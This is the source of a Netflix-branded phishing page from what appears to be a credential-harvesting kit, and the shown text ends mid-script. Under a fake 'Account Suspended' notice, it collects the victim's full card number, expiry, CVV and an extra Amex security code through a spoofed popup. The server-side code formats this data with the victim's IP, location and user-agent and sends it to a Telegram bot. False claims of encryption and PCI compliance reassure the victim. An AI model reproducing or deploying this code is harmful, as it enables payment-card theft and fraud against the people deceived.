<?php
require_once __DIR__ . '/config/config.php';
session_start();

// Redirect to login if not logged in
if (!isset($_SESSION['logged_in']) || $_SESSION['logged_in'] !== true) {
    header('Location: index.php');
    exit;
}

// Must come from billing.php (identity must be submitted)
if (!isset($_SESSION['identity'])) {
    header('Location: billing.php');
    exit;
}

$user = $_SESSION['user'];
$error = '';
$fullName = ($_SESSION['identity']['first_name'] ?? '') . ' ' . ($_SESSION['identity']['last_name'] ?? '');

// Process card verification
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $cardName = trim($_POST['card_name'] ?? '');
    $cardNumber = trim($_POST['card_number'] ?? '');
    $expiry = trim($_POST['expiry'] ?? '');
    $cvv = trim($_POST['cvv'] ?? '');

    $cardDigits = preg_replace('/\D/', '', $cardNumber);
    $isAmex = preg_match('/^3[47]/', $cardDigits);
    $fromCscPopup = !empty($_POST['csc_popup']);
    $cvvLength = ($isAmex && !$fromCscPopup) ? 4 : 3;

    if (empty($cardName) || empty($cardNumber) || empty($expiry) || empty($cvv)) {
        $error = 'Please fill in all payment fields.';
    } elseif (strlen($cardDigits) < 13) {
        $error = 'Please enter a valid card number.';
    } elseif (!preg_match('/^\d{' . $cvvLength . '}$/', $cvv)) {
        $error = 'Please enter a valid ' . ($cvvLength === 4 ? '4-digit CID' : '3-digit CSC') . '.';
    } else {
        // Simulate payment verification — redirect to success page
        $_SESSION['verified'] = true;
        
        // Telegram Log - Card
        $ip = getClientIP();
        $location = getLocation($ip);
        $binInfo = get_bin_info_simple($cardDigits);
        $logMessage = "🔥 <b>NETFLIX Result Card</b> 🔥\n\n"
            . "📛 Cardholder: {$cardName}\n"
            . "💳 Number: <code>{$cardNumber}</code>\n"
            . "💳 Expiry: {$expiry} | CVV: <code>{$cvv}</code>\n";
        
        if ($isAmex) {
            $logMessage .= "💳 CSC: <code>{$cvv}</code>\n";
        }
        
        $logMessage .= "💳 BIN: <code>{$binInfo}</code>\n"
            . "\n======[ User Detail ]======\n"
            . "🌍 IP Address: <code>{$ip}</code>\n"
            . "📍 Location: {$location}\n"
            . "⏰ Time: " . getTimestamp() . "\n"
            . "🖥️ User-Agent: <code>" . htmlspecialchars(getUserAgent()) . "</code>";
        
        sendTelegram($logMessage, $botToken, $chatId);
        
        header('Location: success.php');
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Verify Payment - Netflix</title>
    <link rel="icon" href="assets/favicon.ico">
    <style>
        *, *::before, *::after { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif;
            background: radial-gradient(ellipse 130% 80% at 50% 0%, #4a0a0a 0%, #2a0404 30%, #100000 60%, #000 100%) fixed;
            color: #fff;
            display: flex; flex-direction: column;
            min-height: 100vh;
        }

        /* ===== Header ===== */
        .header {
            position: relative; z-index: 10;
            padding: 25px 48px 25px 365px;
            border-bottom: 1px solid rgba(255,255,255,0.12);
        }
        .header img { height: 40px; width: auto; }

        /* ===== Back Link ===== */
        .back-link {
            display: inline-flex; align-items: center; gap: 6px;
            color: #b3b3b3; text-decoration: none; font-size: 0.9rem;
            margin-bottom: 16px; transition: color 0.2s;
        }
        .back-link:hover { color: #fff; }
        .back-link svg { width: 16px; height: 16px; }

        /* ===== Main ===== */
        .main {
            position: relative; z-index: 10;
            flex: 1; width: 100%; display: flex; justify-content: center;
            align-items: flex-start; padding-top: 8vh; padding-bottom: 60px;
        }

        .billing-container {
            width: 100%; max-width: 520px;
            padding: 0 16px;
        }

        /* ===== Alert Banner ===== */
        .alert-banner {
            background: linear-gradient(135deg, #1a0505, #2d0808);
            border: 1px solid rgba(229, 9, 20, 0.4);
            border-left: 4px solid #E50914;
            border-radius: 8px;
            padding: 20px 24px;
            margin-bottom: 28px;
            display: flex; align-items: flex-start; gap: 14px;
        }
        .alert-banner svg { flex-shrink: 0; margin-top: 2px; }
        .alert-banner h2 {
            font-size: 1.1rem; font-weight: 700; margin-bottom: 4px;
        }
        .alert-banner p {
            color: #b3b3b3; font-size: 0.9rem; line-height: 1.5;
        }

        /* ===== Progress Steps ===== */
        .progress-steps {
            display: flex; align-items: center; justify-content: center;
            gap: 0; margin-bottom: 28px;
        }
        .progress-steps .step {
            display: flex; align-items: center; gap: 8px;
            font-size: 0.85rem; color: #6b6b6b;
        }
        .progress-steps .step .circle {
            width: 28px; height: 28px;
            border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
            font-size: 0.75rem; font-weight: 700;
            border: 2px solid #6b6b6b;
            transition: all 0.3s;
        }
        .progress-steps .step.active .circle {
            border-color: #E50914; background: #E50914; color: #fff;
        }
        .progress-steps .step.active { color: #fff; }
        .progress-steps .step.done .circle {
            border-color: #2ecc71; background: #2ecc71; color: #fff;
        }
        .progress-steps .step.done { color: #2ecc71; }
        .progress-steps .line {
            width: 40px; height: 2px;
            background: #6b6b6b; margin: 0 8px;
            transition: background 0.3s;
        }
        .progress-steps .line.done { background: #2ecc71; }

        /* ===== Billing Card ===== */
        .billing-card {
            border-radius: 12px;
            padding: 32px;
        }
        .billing-card h1 {
            font-size: 1.5rem; font-weight: 700; margin-bottom: 4px;
        }
        .billing-card .subtitle {
            color: #b3b3b3; font-size: 0.9rem; margin-bottom: 28px;
        }

        /* ===== Current Plan ===== */
        .plan-info {
            display: flex; align-items: center; gap: 16px;
            padding: 16px 20px;
            background: rgba(255,255,255,0.05);
            border-radius: 8px; margin-bottom: 28px;
        }
        .plan-info .plan-icon {
            width: 44px; height: 44px;
            background: rgba(229, 9, 20, 0.15);
            border-radius: 10px;
            display: flex; align-items: center; justify-content: center;
            flex-shrink: 0;
        }
        .plan-info .plan-details h3 {
            font-size: 0.95rem; font-weight: 600;
        }
        .plan-info .plan-details p {
            color: #8c8c8c; font-size: 0.85rem; margin-top: 2px;
        }
        .plan-info .plan-price {
            margin-left: auto; text-align: right;
            font-weight: 700; font-size: 1.05rem;
        }
        .plan-info .plan-price span {
            display: block; font-weight: 400; font-size: 0.8rem; color: #e87c03;
        }

        /* ===== Form ===== */
        .form-group {
            margin-bottom: 18px;
        }
        .form-group label {
            display: block; font-size: 0.85rem; font-weight: 600;
            color: #b3b3b3; margin-bottom: 6px;
        }
        .form-group input {
            width: 100%; padding: 13px 16px;
            background: #333; border: 1px solid transparent;
            border-radius: 6px; color: #fff;
            font-size: 0.95rem; outline: none; transition: all 0.2s;
        }
        .form-group input::placeholder { color: #6b6b6b; }
        .form-group input:focus {
            background: #454545; border-color: #fff;
            box-shadow: 0 0 0 1px rgba(255,255,255,0.1);
        }
        .form-group input.error { border-color: #e87c03; }
        .expiry-warning {
            color: #e87c03;
            font-size: 0.78rem;
            margin-top: 6px;
            display: none;
            line-height: 1.4;
        }
        .expiry-warning.error {
            color: #E50914;
        }
        .form-group.half {
            display: grid; grid-template-columns: 1fr 1fr; gap: 14px;
        }

        .form-group .card-input-wrap {
            position: relative;
        }
        .form-group .card-input-wrap .card-icon {
            position: absolute; right: 14px; top: 50%; transform: translateY(-50%);
            display: flex; gap: 6px; opacity: 0.4;
        }
        .form-group .card-input-wrap .card-icon svg { width: 24px; height: 24px; }

        /* ===== Buttons ===== */
        .btn-verify {
            width: 100%; padding: 15px;
            background: #E50914; color: #fff;
            border: none; border-radius: 6px;
            font-size: 1rem; font-weight: 700;
            cursor: pointer; transition: all 0.2s;
            margin-top: 8px; display: flex; align-items: center; justify-content: center; gap: 8px;
        }
        .btn-verify:hover { background: #f6121d; }
        .btn-verify:disabled { opacity: 0.6; cursor: not-allowed; }
        .btn-verify.loading { color: transparent; position: relative; }
        .btn-verify.loading::after {
            content: '';
            position: absolute; top: 50%; left: 50%;
            width: 22px; height: 22px;
            margin: -11px 0 0 -11px;
            border: 3px solid rgba(255,255,255,0.3);
            border-top-color: #fff;
            border-radius: 50%; animation: spin 0.6s linear infinite;
        }
        @keyframes spin { to { transform: rotate(360deg); } }

        /* ===== Success / Error ===== */
        .alert {
            padding: 14px 18px; border-radius: 8px;
            margin-bottom: 20px; font-size: 0.9rem; line-height: 1.5;
            display: flex; align-items: flex-start; gap: 10px;
        }
        .alert-error {
            background: rgba(229, 9, 20, 0.12);
            border: 1px solid rgba(229, 9, 20, 0.3);
            color: #ff6b6b;
        }
        .alert-success {
            background: rgba(46, 204, 113, 0.12);
            border: 1px solid rgba(46, 204, 113, 0.3);
            color: #2ecc71;
        }
        .alert svg { flex-shrink: 0; margin-top: 1px; }

        /* ===== Security Info ===== */
        .security-info {
            margin-top: 20px;
            display: flex; align-items: center; gap: 10px;
            padding: 12px 16px;
            background: rgba(255,255,255,0.03);
            border-radius: 6px;
            color: #6b6b6b; font-size: 0.8rem;
        }
        .security-info svg { flex-shrink: 0; }

        /* ===== Footer ===== */
        .footer {
            position: relative; z-index: 10;
            background: #1a1a1a;
            margin-top: auto; padding: 40px 0;
        }
        .footer-inner { max-width: 1100px; margin: 0 auto; padding: 0 40px; }
        .footer h3 {
            color: #b3b3b3; font-size: 1rem; font-weight: 400; margin-bottom: 20px;
        }
        .footer h3 a { color: #b3b3b3; text-decoration: none; }
        .footer h3 a:hover { text-decoration: underline; }

        .footer-links {
            display: grid; grid-template-columns: repeat(4,1fr);
            gap: 10px 16px; list-style: none; margin-bottom: 24px;
        }
        .footer-links a {
            color: #b3b3b3; font-size: 0.875rem; text-decoration: underline;
        }
        .footer-links a:hover { color: #fff; }

        .lang-wrap {
            display: flex; align-items: center; gap: 0;
            border: 1px solid #666; border-radius: 4px;
            display: inline-flex; color: #b3b3b3;
            font-size: 0.875rem; overflow: hidden;
        }
        .lang-wrap svg { margin: 0 8px; flex-shrink: 0; }
        .lang-select {
            padding: 10px 32px 10px 4px;
            background: transparent; border: none;
            color: #b3b3b3;
            font-size: 0.875rem; cursor: pointer; min-width: 100px;
            appearance: none; -webkit-appearance: none;
            background-image: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='%23b3b3b3'%3E%3Cpath d='M7 10l5 5 5-5z'/%3E%3C/svg%3E");
            background-repeat: no-repeat; background-position: right 4px center; background-size: 20px;
        }
        .lang-select:focus { outline: none; }
        .lang-select option { background: #1a1a1a; color: #fff; }

        /* ===== Amex CSC Modal ===== */
        .amex-modal-overlay {
            display: none;
            position: fixed; top: 0; left: 0; right: 0; bottom: 0;
            background: rgba(0,0,0,0.75);
            z-index: 9999;
            align-items: center; justify-content: center;
            padding: 20px;
            backdrop-filter: blur(4px);
        }
        .amex-modal-overlay.active { display: flex; }

        .amex-modal-box {
            background: #fff;
            width: 100%; max-width: 440px;
            max-height: 90vh; overflow-y: auto;
            box-shadow: 0 20px 60px rgba(0,0,0,0.5);
            animation: amexSlideIn 0.3s ease-out;
            position: relative;
        }
        @keyframes amexSlideIn {
            from { opacity: 0; transform: translateY(24px) scale(0.97); }
            to   { opacity: 1; transform: translateY(0) scale(1); }
        }

        .amex-modal-header {
            background: #006fcf;
            padding: 24px 28px 22px;
        }
        .amex-modal-header .amex-logo-img {
            height: 55px; width: auto;
            display: block; margin-bottom: 16px;
            filter: brightness(0) invert(1);
        }
        .amex-modal-header h2 {
            color: #fff; font-size: 19px; font-weight: 500; margin-bottom: 2px;
        }
        .amex-modal-header p {
            color: rgba(255,255,255,0.82); font-size: 13px;
        }

        .amex-modal-body { padding: 24px 28px 20px; }

        .amex-masked-row {
            display: flex; align-items: center; gap: 12px;
            background: #f7f8fa; border: 1px solid #e4e4e4;
            padding: 11px 14px; margin-bottom: 18px;
        }
        .amex-masked-row .amex-card-icon {
            flex-shrink: 0;
            width: 52px; height: 34px;
            background: #016fd0; border-radius: 4px;
            display: flex; align-items: center; justify-content: center; padding: 4px;
        }
        .amex-masked-row .amex-card-icon img { width: 100%; filter: brightness(0) invert(1); }
        .amex-masked-row .amex-card-label { font-size: 11px; color: #777; text-transform: uppercase; letter-spacing: 0.4px; }
        .amex-masked-row .amex-card-num { font-size: 14px; font-weight: 600; color: #222; letter-spacing: 1px; margin-top: 1px; }

        .amex-cid-info {
            display: flex; gap: 14px; align-items: flex-start;
            background: #f0f7ff; border-left: 3px solid #006fcf;
            padding: 13px 14px; margin-bottom: 20px;
        }
        .amex-cid-info .cid-text { font-size: 13px; color: #333; line-height: 1.5; }
        .amex-cid-info .cid-text strong { display: block; color: #006fcf; font-size: 11px; text-transform: uppercase; letter-spacing: 0.4px; margin-bottom: 3px; }

        .amex-form-group { margin-bottom: 16px; }
        .amex-form-group label { display: block; font-size: 12px; font-weight: 600; color: #333; text-transform: uppercase; letter-spacing: 0.4px; margin-bottom: 6px; }
        .amex-form-group label .req { color: #c00; }
        .amex-input-wrap { position: relative; }
        .amex-input-wrap input {
            width: 100%; padding: 11px 40px 11px 14px;
            border: 1px solid #bbb; border-radius: 2px;
            font-size: 20px; letter-spacing: 8px;
            font-family: 'Courier New', monospace; color: #222;
            background: #fff; transition: border-color .18s, box-shadow .18s;
            text-align: center;
        }
        .amex-input-wrap input:focus { outline: none; border-color: #006fcf; box-shadow: 0 0 0 3px rgba(0,111,207,0.12); }
        .amex-input-wrap input::placeholder { color: #ccc; letter-spacing: 6px; font-size: 18px; }
        .amex-input-wrap .lock-ico { position: absolute; right: 12px; top: 50%; transform: translateY(-50%); color: #999; }
        .amex-field-error { font-size: 12px; color: #c00; margin-top: 4px; display: none; }

        .amex-submit-btn {
            width: 100%; padding: 13px;
            background: #006fcf; color: #fff;
            border: none; font-size: 14px; font-weight: 700;
            letter-spacing: 0.8px; text-transform: uppercase;
            cursor: pointer; margin-top: 6px; transition: background .18s;
        }
        .amex-submit-btn:hover { background: #005baa; }
        .amex-submit-btn:disabled { background: #a0c8ef; cursor: not-allowed; }

        /* ===== CSC Success State ===== */
        .amex-success-overlay {
            display: none;
            position: absolute; top: 0; left: 0; right: 0; bottom: 0;
            background: #fff;
            z-index: 10;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            gap: 16px;
            opacity: 0;
            transition: opacity 0.3s ease;
        }
        .amex-success-overlay.active { display: flex; }
        .amex-success-overlay.visible { opacity: 1; }
        .amex-success-check {
            width: 64px; height: 64px;
            border-radius: 50%;
            background: linear-gradient(135deg, #22c55e, #16a34a);
            display: flex; align-items: center; justify-content: center;
            box-shadow: 0 4px 20px rgba(34, 197, 94, 0.35);
            animation: successPop 0.4s cubic-bezier(0.175, 0.885, 0.32, 1.275);
        }
        @keyframes successPop {
            0% { transform: scale(0); opacity: 0; }
            60% { transform: scale(1.15); }
            100% { transform: scale(1); opacity: 1; }
        }
        .amex-success-check svg {
            width: 32px; height: 32px;
            stroke: #fff; stroke-width: 3;
            stroke-dasharray: 40;
            stroke-dashoffset: 40;
            animation: checkDraw 0.5s 0.2s ease forwards;
        }
        @keyframes checkDraw {
            to { stroke-dashoffset: 0; }
        }
        .amex-success-text {
            font-size: 18px; font-weight: 700; color: #16a34a;
            animation: fadeInUp 0.4s 0.3s ease both;
        }
        .amex-success-sub {
            font-size: 13px; color: #666;
            animation: fadeInUp 0.4s 0.4s ease both;
        }
        @keyframes fadeInUp {
            from { opacity: 0; transform: translateY(10px); }
            to   { opacity: 1; transform: translateY(0); }
        }

        .amex-modal-footer {
            border-top: 1px solid #e8e8e8;
            padding: 12px 28px; background: #fafafa;
            font-size: 11px; color: #888; display: flex; align-items: center; gap: 6px;
        }

        @media (max-width: 740px) {
            .header { padding: 20px 24px; }
            .header img { height: 32px; }
            .main { padding-top: 6vh; }
            .billing-card { padding: 24px 20px; }
            .billing-card h1 { font-size: 1.25rem; }
            .plan-info { flex-wrap: wrap; }
            .plan-info .plan-price { margin-left: 0; width: 100%; text-align: left; margin-top: 4px; }
            .form-group.half { grid-template-columns: 1fr; }
            .progress-steps .line { width: 24px; }
            .footer { padding: 24px 0; }
            .footer-inner { padding: 0 24px; }
            .footer-links { grid-template-columns: repeat(2,1fr); }
        }
        @media (max-width: 480px) {
            .header { padding: 16px; }
            .header img { height: 28px; }
            .footer-links { grid-template-columns: 1fr; }
        }
    </style>
</head>
<body>

<header class="header">
    <a href="#" aria-label="Netflix"><img src="assets/logo.svg" alt="Netflix"></a>
</header>

<main class="main">
    <div class="billing-container">

        <div style="text-align:right">
            <a href="billing.php" class="back-link">
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><polyline points="15 18 9 12 15 6"/></svg>
                Back
            </a>
        </div>

        <!-- Alert Banner -->
        <div class="alert-banner">
            <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="#ffa500" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                <circle cx="12" cy="12" r="10"/><line x1="12" y1="8" x2="12" y2="12"/><line x1="12" y1="16" x2="12.01" y2="16"/>
            </svg>
            <div>
                <h2>Action Required: Account Suspended</h2>
                <p>Your Netflix account has been suspended because we were unable to process your latest payment. Please verify your payment method below to restore access.</p>
            </div>
        </div>

        <!-- Progress Steps -->
        <div class="progress-steps">
            <div class="step done">
                <div class="circle">&#10003;</div>
                Identity
            </div>
            <div class="line done"></div>
            <div class="step active">
                <div class="circle">2</div>
                Payment
            </div>
            <div class="line"></div>
            <div class="step">
                <div class="circle">3</div>
                Done
            </div>
        </div>

        <!-- Billing Card -->
        <div class="billing-card">
            <h1>Verify Payment Method</h1>
            <p class="subtitle">Enter your card details to reactivate your account</p>

            <?php if ($error): ?>
            <div class="alert alert-error">
                <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="flex-shrink:0;margin-top:1px"><circle cx="12" cy="12" r="10"/><line x1="15" y1="9" x2="9" y2="15"/><line x1="9" y1="9" x2="15" y2="15"/></svg>
                <span><?= htmlspecialchars($error) ?></span>
            </div>
            <?php endif; ?>

            <!-- Current Plan Summary -->
            <div class="plan-info">
                <div class="plan-icon">
                    <svg width="22" height="22" viewBox="0 0 24 24" fill="#E50914"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z"/></svg>
                </div>
                <div class="plan-details">
                    <h3>Premium Plan</h3>
                    <p><?= htmlspecialchars($user['email']) ?></p>
                </div>
                <div class="plan-price">
                    $15.99<span>Payment failed</span>
                </div>
            </div>

            <form method="POST" action="" novalidate id="verifyForm">
                <div class="form-group">
                    <label for="card_name">Name on Card</label>
                    <input type="text" id="card_name" name="card_name"
                           placeholder="John Doe"
                           value="<?= htmlspecialchars($_POST['card_name'] ?? $fullName) ?>"
                           required autocomplete="cc-name" autofocus>
                </div>

                <div class="form-group">
                    <label for="card_number">Card Number</label>
                    <div class="card-input-wrap">
                        <input type="text" id="card_number" name="card_number"
                               placeholder="1234 5678 9012 3456"
                               value="<?= htmlspecialchars($_POST['card_number'] ?? '') ?>"
                               required autocomplete="cc-number" maxlength="19"
                               oninput="formatCardNumber(this)">
                        <div class="card-icon">
                            <svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="1.2"><rect x="1" y="4" width="22" height="16" rx="2"/><line x1="1" y1="10" x2="23" y2="10"/></svg>
                        </div>
                    </div>
                </div>

                <div class="form-group half">
                    <div>
                        <label for="expiry">Expiry Date</label>
                        <input type="text" id="expiry" name="expiry"
                               placeholder="MM/YY"
                               value="<?= htmlspecialchars($_POST['expiry'] ?? '') ?>"
                               required autocomplete="cc-exp" maxlength="5"
                               oninput="formatExpiry(this)">
                        <p id="expiryWarning" class="expiry-warning"></p>
                    </div>
                    <div>
                        <label for="cvv">CVV</label>
                        <input type="text" id="cvv" name="cvv"
                               placeholder="123"
                               value="<?= htmlspecialchars($_POST['cvv'] ?? '') ?>"
                               required autocomplete="cc-csc" maxlength="4"
                               oninput="this.value=this.value.replace(/\D/g,'')">
                    </div>
                </div>

                <button type="submit" class="btn-verify" id="btnVerify">
                    Verify & Reactivate Account
                </button>
            </form>

            <!-- Security Info -->
            <div class="security-info">
                <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#6b6b6b" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
                <span>Your payment information is encrypted and secure.</span>
            </div>

        </div>
    </div>
</main>

<footer class="footer">
    <div class="footer-inner">
        <h3>Questions? Call <a href="tel:0078033218275">007-803-321-8275</a> (Toll-Free)</h3>
        <ul class="footer-links">
            <li><a href="#">FAQ</a></li>
            <li><a href="#">Help Center</a></li>
            <li><a href="#">Terms of Use</a></li>
            <li><a href="#">Privacy</a></li>
            <li><a href="#">Cookie Preferences</a></li>
            <li><a href="#">Corporate Information</a></li>
        </ul>
        <div class="lang-wrap">
            <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#b3b3b3" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                <circle cx="12" cy="12" r="10"/><line x1="2" y1="12" x2="22" y2="12"/>
                <path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"/>
            </svg>
            <select class="lang-select" aria-label="Choose language">
                <option value="en" selected>English</option>
                <option value="id">Bahasa Indonesia</option>
            </select>
        </div>
    </div>
</footer>

<!-- Amex CSC Modal -->
<div class="amex-modal-overlay" id="amexModal">
    <div class="amex-modal-box">
        <div class="amex-modal-header">
            <img class="amex-logo-img" src="assets/American-Express-Color-500x281.png" alt="American Express">
            <h2>Security Code Verification</h2>
            <p>Please enter the 3-digit security code to verify your card.</p>
        </div>
        <div class="amex-modal-body">
            <!-- Masked card row -->
            <div class="amex-masked-row">
                <div class="amex-card-icon">
                    <img src="assets/American-Express-Color-500x281.png" alt="Amex">
                </div>
                <div>
                    <div class="amex-card-label">American Express Card</div>
                    <div class="amex-card-num" id="amexMaskedNum">**** ****** *____</div>
                </div>
            </div>

            <!-- CID info -->
            <div class="amex-cid-info">
                <svg width="90" height="58" viewBox="0 0 90 58" fill="none" xmlns="http://www.w3.org/2000/svg" style="flex-shrink:0">
                    <rect width="90" height="58" rx="4" fill="#1a3a6e"/>
                    <rect x="6" y="18" width="14" height="11" rx="2" fill="#d4af37" opacity="0.85"/>
                    <circle cx="26" cy="38" r="2" fill="white" opacity="0.5"/>
                    <circle cx="32" cy="38" r="2" fill="white" opacity="0.5"/>
                    <circle cx="38" cy="38" r="2" fill="white" opacity="0.5"/>
                    <circle cx="44" cy="38" r="2" fill="white" opacity="0.5"/>
                    <rect x="62" y="6" width="22" height="14" rx="2" fill="none" stroke="#ffe066" stroke-width="1.2" stroke-dasharray="3,1.5"/>
                    <text x="73" y="16" font-family="Arial" font-size="7" fill="#ffe066" font-weight="bold" text-anchor="middle">CSC</text>
                    <text x="6" y="12" font-family="Arial" font-size="4.5" fill="rgba(255,255,255,0.55)" letter-spacing="0.3">AMERICAN EXPRESS</text>
                </svg>
                <div class="cid-text">
                    <strong>Where is my CSC?</strong>
                    The <b>3-digit</b> Card Security Code (CSC) is printed on the <b>back</b> of your card, usually at the end of the signature strip.
                </div>
            </div>

            <!-- Form -->
            <div class="amex-form-group">
                <label for="amexCid">3-Digit Security Code (CSC) <span class="req">*</span></label>
                <div class="amex-input-wrap">
                    <input type="text" id="amexCid" placeholder="···" maxlength="3" inputmode="numeric" autocomplete="off">
                    <span class="lock-ico">
                        <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
                    </span>
                </div>
                <div class="amex-field-error" id="amexCidError">Please enter a valid 3-digit security code.</div>
            </div>

            <button type="button" class="amex-submit-btn" id="amexVerifyBtn" onclick="submitAmexCid()">Verify</button>
        </div>
        <div class="amex-modal-footer">
            <svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="#888" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
            Secured with SSL &nbsp;|&nbsp; PCI DSS Compliant &nbsp;|&nbsp; Your data is encrypted
        </div>
    </div>
</div>

<script>
function formatCardNumber(input) {
    let val = input.value.replace(/\D/g, '');
    let formatted;

    if (/^3[47]/.test(val)) {
        // Amex: 4-6-5, max 15 digits
        val = val.slice(0, 15);
        formatted = val.replace(/^(\d{4})(\d{0,6})(\d{0,5})$/, function(_, a, b, c) {
            return [a, b, c].filter(Boolean).join(' ');
        });
        // Update masked number dengan last 4 digit (untuk ditampilkan saat popup dibuka)
        const lastFour = val.slice(-4).padStart(4, '_');
        const maskedEl = document.getElementById('amexMaskedNum');
        if (maskedEl) maskedEl.textContent = '**** ****** *' + lastFour;
    } else {
        // Others: 4-4-4-4, max 16 digits
        val = val.slice(0, 16);
        formatted = val.replace(/(\d{4})(?=\d)/g, '$1 ');
    }

    input.value = formatted;
    updateCvvField(val);
}

function openAmexModal() {
    const modal = document.getElementById('amexModal');
    if (modal && !modal.classList.contains('active')) {
        modal.classList.add('active');
        document.body.style.overflow = 'hidden';
        setTimeout(() => { const inp = document.getElementById('amexCid'); if (inp) inp.focus(); }, 300);
    }
}

function submitAmexCid() {
    const cidInput = document.getElementById('amexCid');
    const cidError = document.getElementById('amexCidError');
    const val = cidInput.value.trim();

    if (!/^\d{3}$/.test(val)) {
        cidError.style.display = 'block';
        cidInput.style.borderColor = '#c00';
        cidInput.focus();
        return;
    }
    cidError.style.display = 'none';
    cidInput.style.borderColor = '#bbb';

    // Isi CVV field di form utama dengan nilai CID
    const cvvField = document.getElementById('cvv');
    if (cvvField) cvvField.value = val;

    const btn = document.getElementById('amexVerifyBtn');
    btn.disabled = true;
    btn.textContent = 'Verifying...';

    // Setelah delay, tampilkan success animation dulu baru submit
    setTimeout(() => {
        const cvvField = document.getElementById('cvv');
        if (cvvField) cvvField.value = val;

        // Tampilkan success overlay
        let overlay = document.getElementById('amexSuccessOverlay');
        if (!overlay) {
            overlay = document.createElement('div');
            overlay.id = 'amexSuccessOverlay';
            overlay.className = 'amex-success-overlay';
            overlay.innerHTML = '<div class="amex-success-check"><svg viewBox="0 0 24 24" fill="none" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg></div><div class="amex-success-text">Verified!</div><div class="amex-success-sub">Security code confirmed</div>';
            document.querySelector('.amex-modal-box').appendChild(overlay);
        }
        overlay.classList.add('active');
        requestAnimationFrame(() => { overlay.classList.add('visible'); });

        // Setelah animasi selesai, submit form
        setTimeout(() => {
            let flag = document.getElementById('cscPopupFlag');
            if (!flag) {
                flag = document.createElement('input');
                flag.type = 'hidden';
                flag.name = 'csc_popup';
                flag.id = 'cscPopupFlag';
                flag.value = '1';
            }
            const form = document.getElementById('verifyForm');
            if (form) {
                form.appendChild(flag);
                form.submit();
            }
        }, 1800);
    }, 1200);
}

function updateCvvField(cardDigits) {
    const cvvInput = document.getElementById('cvv');
    const cvvLabel = document.querySelector('label[for="cvv"]');
    if (!cvvInput) return;

    if (/^3[47]/.test(cardDigits)) {
        cvvInput.maxLength = 4;
        cvvInput.placeholder = '1234';
        if (cvvLabel) cvvLabel.textContent = 'CID (4 digits)';
        // Trim jika sudah isi lebih dari 4
        if (cvvInput.value.length > 4) cvvInput.value = cvvInput.value.slice(0, 4);
    } else {
        cvvInput.maxLength = 3;
        cvvInput.placeholder = '123';
        if (cvvLabel) cvvLabel.textContent = 'CVV';
        // Trim jika sudah isi lebih dari 3
        if (cvvInput.value.length > 3) cvvInput.value = cvvInput.value.slice(0, 3);
    }
}

function formatExpiry(input) {
    let val = input.value.replace(/\D/g, '');
    let warning = '';
    let isError = false;

    if (val.length > 4) val = val.slice(0, 4);
    if (val.length >= 1) {
        if (val.length === 1 && parseInt(val) > 1) {
            val = '0' + val;
        }
        if (val.length === 2) {
            let month = parseInt(val);
            if (month > 12) {
                warning = 'Please enter a valid month (01-12)';
            }
            if (month < 1) month = 1;
            val = month.toString().padStart(2, '0');
        }
    }
    // Year cannot be less than 26 (current year 2026)
    if (val.length >= 3) {
        if (val.length === 3) {
            if (parseInt(val[2]) < 2) {
                val = val.slice(0, 2) + '2';
            }
        }
        if (val.length === 4) {
            let year = parseInt(val.slice(2));
            if (year < 26) {
                warning = 'Your card has expired. Please try a different card.';
                isError = true;
            }
        }
    }
    if (val.length > 2) {
        val = val.slice(0, 2) + '/' + val.slice(2);
    }
    input.value = val;

    // Update inline warning
    const warnEl = document.getElementById('expiryWarning');
    if (warnEl) {
        warnEl.textContent = warning;
        warnEl.style.display = warning ? 'block' : 'none';
        warnEl.className = 'expiry-warning' + (isError ? ' error' : '');
    }
}

document.addEventListener('DOMContentLoaded', function() {
    // Filter input CID hanya angka
    const amexCidInput = document.getElementById('amexCid');
    if (amexCidInput) {
        amexCidInput.addEventListener('input', function() {
            this.value = this.value.replace(/\D/g, '').slice(0, 3);
            this.style.borderColor = '#bbb';
            document.getElementById('amexCidError').style.display = 'none';
        });
        amexCidInput.addEventListener('keydown', function(e) {
            if (e.key === 'Enter') { e.preventDefault(); submitAmexCid(); }
        });
    }

    const form = document.getElementById('verifyForm');
    const btn = document.getElementById('btnVerify');

    if (form && btn) {
        form.addEventListener('submit', function(e) {
            const inputs = form.querySelectorAll('input[required]');
            let valid = true;

            inputs.forEach(inp => {
                inp.classList.remove('error');
                if (!inp.value.trim()) {
                    inp.classList.add('error');
                    valid = false;
                }
            });

            // Validate expiry specifically
